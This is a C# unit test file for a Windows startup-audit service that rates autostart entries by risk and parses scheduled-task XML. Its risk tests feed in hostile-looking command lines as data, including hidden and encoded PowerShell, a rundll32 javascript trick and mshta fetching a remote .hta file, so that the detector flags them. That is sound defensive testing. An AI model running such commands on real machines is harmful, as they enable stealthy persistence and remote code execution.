using FluentAssertions;
using LaptopTesterPro.Core.Services;

namespace LaptopTesterPro.Tests.Services;

public class StartupAuditServiceTests
{
    [Theory]
    [InlineData(@"C:\Windows\System32\SecurityHealthSystray.exe", "SecurityHealth", StartupRiskHint.Low)]
    [InlineData(@"C:\Program Files\Microsoft OneDrive\OneDrive.exe", "OneDrive", StartupRiskHint.Low)]
    [InlineData(@"C:\Program Files\Adobe\Acrobat\Acrobat.exe", "Adobe", StartupRiskHint.Low)]
    public void EvaluateRisk_KnownSafePaths_ReturnsLow(string command, string name, StartupRiskHint expected)
    {
        var (risk, reason) = StartupAuditService.EvaluateRisk(name, command, StartupLocationKind.HkcuRun);

        risk.Should().Be(expected);
        reason.Should().NotBeNullOrWhiteSpace();
    }

    [Theory]
    [InlineData(@"C:\Users\Bob\AppData\Local\Temp\update.exe", "update")]
    [InlineData(@"%TEMP%\payload.bat", "payload")]
    [InlineData(@"C:\Users\Bob\Downloads\setup.exe", "setup")]
    [InlineData(@"C:\Users\Bob\AppData\Roaming\evil.vbs", "evil")]
    [InlineData(@"wscript.exe C:\Users\Bob\app.vbs", "wscript")]
    public void EvaluateRisk_TempOrScriptPaths_ReturnsMedium(string command, string name)
    {
        var (risk, _) = StartupAuditService.EvaluateRisk(name, command, StartupLocationKind.HkcuRun);

        risk.Should().Be(StartupRiskHint.Medium);
    }

    [Fact]
    public void EvaluateRisk_DoubleExtensionExe_ReturnsMedium()
    {
        var (risk, reason) = StartupAuditService.EvaluateRisk(
            "invoice",
            @"C:\Users\Bob\AppData\Roaming\invoice.pdf.exe",
            StartupLocationKind.UserStartupFolder);

        risk.Should().Be(StartupRiskHint.Medium);
        reason.Should().Contain("Double-extension");
    }

    [Fact]
    public void EvaluateRisk_UnknownAppDataExe_ReturnsUnknown()
    {
        var (risk, _) = StartupAuditService.EvaluateRisk(
            "MyCustomApp",
            @"C:\Users\Bob\AppData\Roaming\MyCustomApp\app.exe",
            StartupLocationKind.HkcuRun);

        risk.Should().Be(StartupRiskHint.Unknown);
    }

    [Theory]
    [InlineData(0, 0, 0, 100)]
    [InlineData(5, 0, 0, 100)]
    [InlineData(5, 1, 0, 83)]  // 100 - 17
    [InlineData(5, 0, 1, 94)]  // 100 - 6
    public void CalculateHealthScore_AppliesExpectedPenalty(
        int total, int medium, int unknown, int expected)
    {
        StartupAuditService.CalculateHealthScore(total, medium, unknown)
            .Should().Be(expected);
    }

    [Theory]
    [InlineData(100, 0, "Healthy")]
    [InlineData(90, 0, "Healthy")]
    [InlineData(80, 1, "Good")]
    [InlineData(60, 2, "Fair")]
    [InlineData(40, 3, "Poor")]
    [InlineData(20, 5, "Critical")]
    public void GetVerdict_MapsScoreBands(int score, int medium, string expected)
    {
        StartupAuditService.GetVerdict(score, medium).Should().Be(expected);
    }

    [Theory]
    [InlineData(true, @"Software\Microsoft\Windows\CurrentVersion\Run", false, StartupLocationKind.HkcuRun)]
    [InlineData(true, @"Software\Microsoft\Windows\CurrentVersion\RunOnce", false, StartupLocationKind.HkcuRunOnce)]
    [InlineData(false, @"Software\Microsoft\Windows\CurrentVersion\Run", false, StartupLocationKind.HklmRun)]
    [InlineData(false, @"Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Run", true, StartupLocationKind.HklmRunWow64)]
    public void ResolveRegistryLocation_MapsKeys(
        bool isHkcu, string path, bool wow64, StartupLocationKind expected)
    {
        StartupAuditService.ResolveRegistryLocation(isHkcu, path, wow64)
            .Should().Be(expected);
    }

    private const string LogonTaskXml = """
        <?xml version="1.0" encoding="UTF-16"?>
        <Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
          <Triggers>
            <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
          </Triggers>
          <Settings><Enabled>true</Enabled></Settings>
          <Actions>
            <Exec>
              <Command>C:\Program Files\Vendor\updater.exe</Command>
              <Arguments>/silent</Arguments>
            </Exec>
          </Actions>
        </Task>
        """;

    [Fact]
    public void ParseScheduledTask_LogonTrigger_IsAutoStartWithCommand()
    {
        var info = StartupAuditService.ParseScheduledTask(LogonTaskXml);

        info.Should().NotBeNull();
        info!.IsAutoStart.Should().BeTrue();
        info.Command.Should().Contain("updater.exe");
        info.Command.Should().Contain("/silent");
    }

    [Fact]
    public void ParseScheduledTask_DisabledTask_IsNotAutoStart()
    {
        var xml = LogonTaskXml.Replace("<Settings><Enabled>true</Enabled></Settings>",
                                       "<Settings><Enabled>false</Enabled></Settings>");

        StartupAuditService.ParseScheduledTask(xml)!.IsAutoStart.Should().BeFalse();
    }

    [Fact]
    public void ParseScheduledTask_TimeTriggerOnly_IsNotAutoStart()
    {
        var xml = LogonTaskXml.Replace(
            "<LogonTrigger><Enabled>true</Enabled></LogonTrigger>",
            "<TimeTrigger><Enabled>true</Enabled></TimeTrigger>");

        StartupAuditService.ParseScheduledTask(xml)!.IsAutoStart.Should().BeFalse();
    }

    [Theory]
    [InlineData("")]
    [InlineData("not valid xml <<<")]
    public void ParseScheduledTask_InvalidXml_ReturnsNull(string xml)
    {
        StartupAuditService.ParseScheduledTask(xml).Should().BeNull();
    }

    [Theory]
    [InlineData(@"Microsoft\Windows\Defrag", true)]
    [InlineData(@"\Microsoft\Windows", true)]
    [InlineData(@"Vendor\Updater", false)]
    [InlineData("", false)]
    public void IsMicrosoftTaskFolder_DetectsMicrosoftSubtree(string folder, bool expected)
    {
        StartupAuditService.IsMicrosoftTaskFolder(folder).Should().Be(expected);
    }

    [Theory]
    [InlineData("\"C:\\Program Files\\Vendor\\svc.exe\" -k run", @"C:\Program Files\Vendor\svc.exe")]
    [InlineData(@"C:\Windows\System32\svchost.exe -k netsvcs", @"C:\Windows\System32\svchost.exe")]
    public void ExtractServiceExecutable_ParsesImagePath(string pathName, string expected)
    {
        StartupAuditService.ExtractServiceExecutable(pathName).Should().Be(expected);
    }

    [Theory]
    [InlineData(@"C:\Program Files\Vendor\svc.exe", true)]
    [InlineData(@"C:\Windows\System32\svchost.exe", false)]
    [InlineData(@"C:\Windows\System32\spoolsv.exe", false)]
    [InlineData("", false)]
    public void ShouldIncludeService_OnlyThirdParty(string exe, bool expected)
    {
        StartupAuditService.ShouldIncludeService(exe).Should().Be(expected);
    }

    [Fact]
    public async Task AnalyzeAsync_RespectsCancellation()
    {
        var sut = new StartupAuditService();
        using var cts = new CancellationTokenSource();
        cts.Cancel();

        var act = () => sut.AnalyzeAsync(cts.Token);

        await act.Should().ThrowAsync<OperationCanceledException>();
    }

    [Fact]
    public async Task AnalyzeAsync_DoesNotThrow_AndReturnsReport()
    {
        // On CI / non-Windows, may return empty/error; should never throw for normal path
        var sut = new StartupAuditService();

        // The Windows scheduled-task store can take longer than 10 seconds to traverse on a busy runner.
        // Keep the test bounded without injecting a cancellation that changes the behavior being verified.
        var report = await sut.AnalyzeAsync().WaitAsync(TimeSpan.FromSeconds(30));

        report.Should().NotBeNull();
        report.Items.Should().NotBeNull();
        report.HealthScore.Should().BeInRange(0, 100);
    }

    [Theory]
    [InlineData(@"C:\Windows\System32\cmd.exe /c powershell -w hidden", "BadCmd", StartupRiskHint.Medium)]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -enc SQBFAFgA", "BadPS", StartupRiskHint.Medium)]
    [InlineData(@"C:\Windows\System32\rundll32.exe javascript:""\..\mshtml,RunHTMLApplication""", "BadRundll", StartupRiskHint.Medium)]
    [InlineData(@"C:\Windows\System32\mshta.exe http://example.com/p.hta", "BadMshta", StartupRiskHint.Medium)]
    [InlineData(@"C:\Windows\System32\SecurityHealthSystray.exe", "SecurityHealth", StartupRiskHint.Low)]
    [InlineData(@"C:\Windows\System32\rundll32.exe shell32.dll,Control_RunDLL hotplug.dll", "HotPlug", StartupRiskHint.Low)]
    [InlineData(@"C:\Windows\System32\cmd.exe /cecho pwned", "CmdNoSpace", StartupRiskHint.Medium)]
    [InlineData(@"C:\Windows\System32\cmd.exe", "BareCmd", StartupRiskHint.Medium)]
    [InlineData(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe Start-Process calc.exe", "PsCmdlet", StartupRiskHint.Medium)]
    [InlineData(@"C:\Program Files\PowerShell\7\pwsh.exe -Command calc", "UnquotedPwsh", StartupRiskHint.Medium)]
    public void EvaluateRisk_System32LolBinsAreMedium_WhileBenignSystem32RemainsLow(
        string command, string name, StartupRiskHint expected)
    {
        var (risk, _) = StartupAuditService.EvaluateRisk(name, command, StartupLocationKind.HklmRun);

        risk.Should().Be(expected);
    }
}
